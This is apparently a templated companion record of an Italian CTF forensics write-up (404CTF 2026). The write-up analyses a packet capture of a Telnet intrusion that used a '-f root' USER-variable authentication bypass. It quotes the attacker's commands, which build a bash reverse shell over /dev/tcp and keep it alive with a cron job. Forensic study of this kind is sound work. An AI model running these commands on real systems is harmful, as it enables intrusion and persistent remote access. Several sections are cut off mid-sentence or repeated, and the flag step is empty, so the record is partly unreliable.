# Exfiltration Kantik [1/3]

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F3A66805BEBAF038`
> Repository: AnouarVision/ctf-writeups
> Original path: 404CTF/2026/Forensics/ExfiltrationKantik1/writeup-it.md
> Source: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/404CTF/2026/Forensics/ExfiltrationKantik1/writeup-it.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** 404 CTF
**Difficulty:** 

## Description

Il file fornito è una cattura di rete (network_capture.pcap). Il primo passo è quello di enumerare tutte le coppie IP presenti nella cattura. Importiamo il nostro file su Wireshark e usiamo: Statistics → Conversations Dalla tab IPv4 vediamo tre host in gioco: .1 (gateway), .133 e .177. La conversazione dominante è .133 ↔ .177 con 131.635 pacchetti e 8 MB di traffico, chiaramente la sessione principale dell'attacco. Notiamo inoltre che è .133 ad iniziare (Packets A→B = 65.803), il che lo identifica come l'attaccante. Dalla tab UDP emergono esclusivamente query DNS generate dalla vittima .177 verso il gateway .1 sulla porta 53. Non compare alcun traffico anomalo. L’intero attacco si svolge inf

## Concept

Reproduce the documented solution for Exfiltration Kantik [1/3] and recover the flag.

## Objective

Reproduce the documented solution for Exfiltration Kantik [1/3] and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Versione Apache e ruolo degli IP
- Identificazione del vettore di accesso iniziale
- Identificazione del vettore di accesso iniziale (command 2)
- Identificazione del vettore di accesso iniziale (command 3)

## Tools

nmap, file, wireshark

## Phases

### analysis: Versione Apache e ruolo degli IP

Su Wireshark, filtrando con http.server contains "Apache" Otteniamo 9 pacchetti, tutte risposte HTTP dalla vittima .177 verso l'attaccante .133. Cliccando sul primo ed espandendo Hypertext Transfer Protocol nel pannello in fondo a sinistra, troviamo subito la versione nel campo Server:: Versione Apache: 2.4.66 IP vittima: {target_ip} Filtriamo con telnet e seguiamo il flusso con Follow → TCP Stream. Nell' output della sessione appare subito l'hostname della macchina: Filtrando con http.reque

**Expected:** Linux 6.1.0-44-amd64 (ch4ton) (pts/0)

### analysis: Identificazione del vettore di accesso iniziale

Analizzando il traffico generato dall’attaccante verso la vittima, emerge chiaramente una connessione diretta alla porta 23 (Telnet). Riprendiamo quindi il flusso dell’attacco e osserviamo l’intera sessione per ricostruire con precisione ciò che è avvenuto: L'attaccante ha impostato la variabile USER al valore -f root. Il daemon telnetd di GNU Inetutils non sanifica questa variabile prima di passarla a /bin/login, che interpreta -f come "force login senza autenticazione". Il risultato è che il s

Documented artifact:
..%..&..&........... ..!.."..'...
..%..&..... ..#..'..$..%..%.........&..&...........!..".."........
..%..&.....#..$
.. .....'.........
..%...........*....".....b........b....	B.
........
........................"...... .38400,38400....'..USER.-f root......XTERM-256COLOR..
...
...
........!......"
........"
..".............	..
........
.............
Linux 6.1.0-44-amd64 (ch4ton) (pts/0)

uname -a

uname -a
Linux ch4ton 6.1.0-44-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.1.164-1 (2026-03-09) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Thu Apr 30 06:50:04 EDT 2026 on tty1

whoami

whoami

id

id
.[?2004hroot@ch4ton:~# uname -a
.[?2004l
.
cat /etc/passwd | grep /home

cat /etc/passwd | grep /home
Linux ch4ton 6.1.0

**Expected:** Linux 6.1.0-44-amd64 (ch4ton) (pts/0)
Last login: Thu Apr 30 06:50:04 EDT 2026 on tty1
...
0 2 * * *    /usr/bin/backup_research_data.sh
*/30 * * * * /usr/bin/sync_experimental_data.sh
*/5 * * * *  /opt/.system_update        ← aggiunto dall'attaccante

### analysis: Identificazione del vettore di accesso iniziale (command 2)

Analizzando il traffico generato dall’attaccante verso la vittima, emerge chiaramente una connessione diretta alla porta 23 (Telnet). Riprendiamo quindi il flusso dell’attacco e osserviamo l’intera sessione per ricostruire con precisione ciò che è avvenuto: L'attaccante ha impostato la variabile USER al valore -f root. Il daemon telnetd di GNU Inetutils non sanifica questa variabile prima di passarla a /bin/login, che interpreta -f come "force login senza autenticazione". Il risultato è che il s

Documented artifact:
whoami   → root
id       → uid=0(root) gid=0(root) groups=0(root)
uname -a → Linux ch4ton 6.1.0-44-amd64 #1 SMP PREEMPT_DYNAMIC Debian
           6.1.164-1 (2026-03-09) x86_64

**Expected:** Linux 6.1.0-44-amd64 (ch4ton) (pts/0)
Last login: Thu Apr 30 06:50:04 EDT 2026 on tty1
...
0 2 * * *    /usr/bin/backup_research_data.sh
*/30 * * * * /usr/bin/sync_experimental_data.sh
*/5 * * * *  /opt/.system_update        ← aggiunto dall'attaccante

### analysis: Identificazione del vettore di accesso iniziale (command 3)

Analizzando il traffico generato dall’attaccante verso la vittima, emerge chiaramente una connessione diretta alla porta 23 (Telnet). Riprendiamo quindi il flusso dell’attacco e osserviamo l’intera sessione per ricostruire con precisione ciò che è avvenuto: L'attaccante ha impostato la variabile USER al valore -f root. Il daemon telnetd di GNU Inetutils non sanifica questa variabile prima di passarla a /bin/login, che interpreta -f come "force login senza autenticazione". Il risultato è che il s

```bash
echo '#!/bin/bash' > /opt/.system_update
echo 'bash -i >& /dev/tcp/{target_ip}/4444 0>&1' >> /opt/.system_update
chmod +x /opt/.system_update
(crontab -l 2>/dev/null; echo '*/5 * * * * /opt/.system_update') | crontab -
```

**Expected:** Linux 6.1.0-44-amd64 (ch4ton) (pts/0)
Last login: Thu Apr 30 06:50:04 EDT 2026 on tty1
...
0 2 * * *    /usr/bin/backup_research_data.sh
*/30 * * * * /usr/bin/sync_experimental_data.sh
*/5 * * * *  /opt/.system_update        ← aggiunto dall'attaccante

### flag_recovery: Flag

Perform the documented Flag step.

Documented artifact:

## Source

- Repository: `AnouarVision/ctf-writeups`
- Path: `404CTF/2026/Forensics/ExfiltrationKantik1/writeup-it.md`
- Commit: `dff6609cbff33e8f116a5157790641860c4357a0`
- URL: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/404CTF/2026/Forensics/ExfiltrationKantik1/writeup-it.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
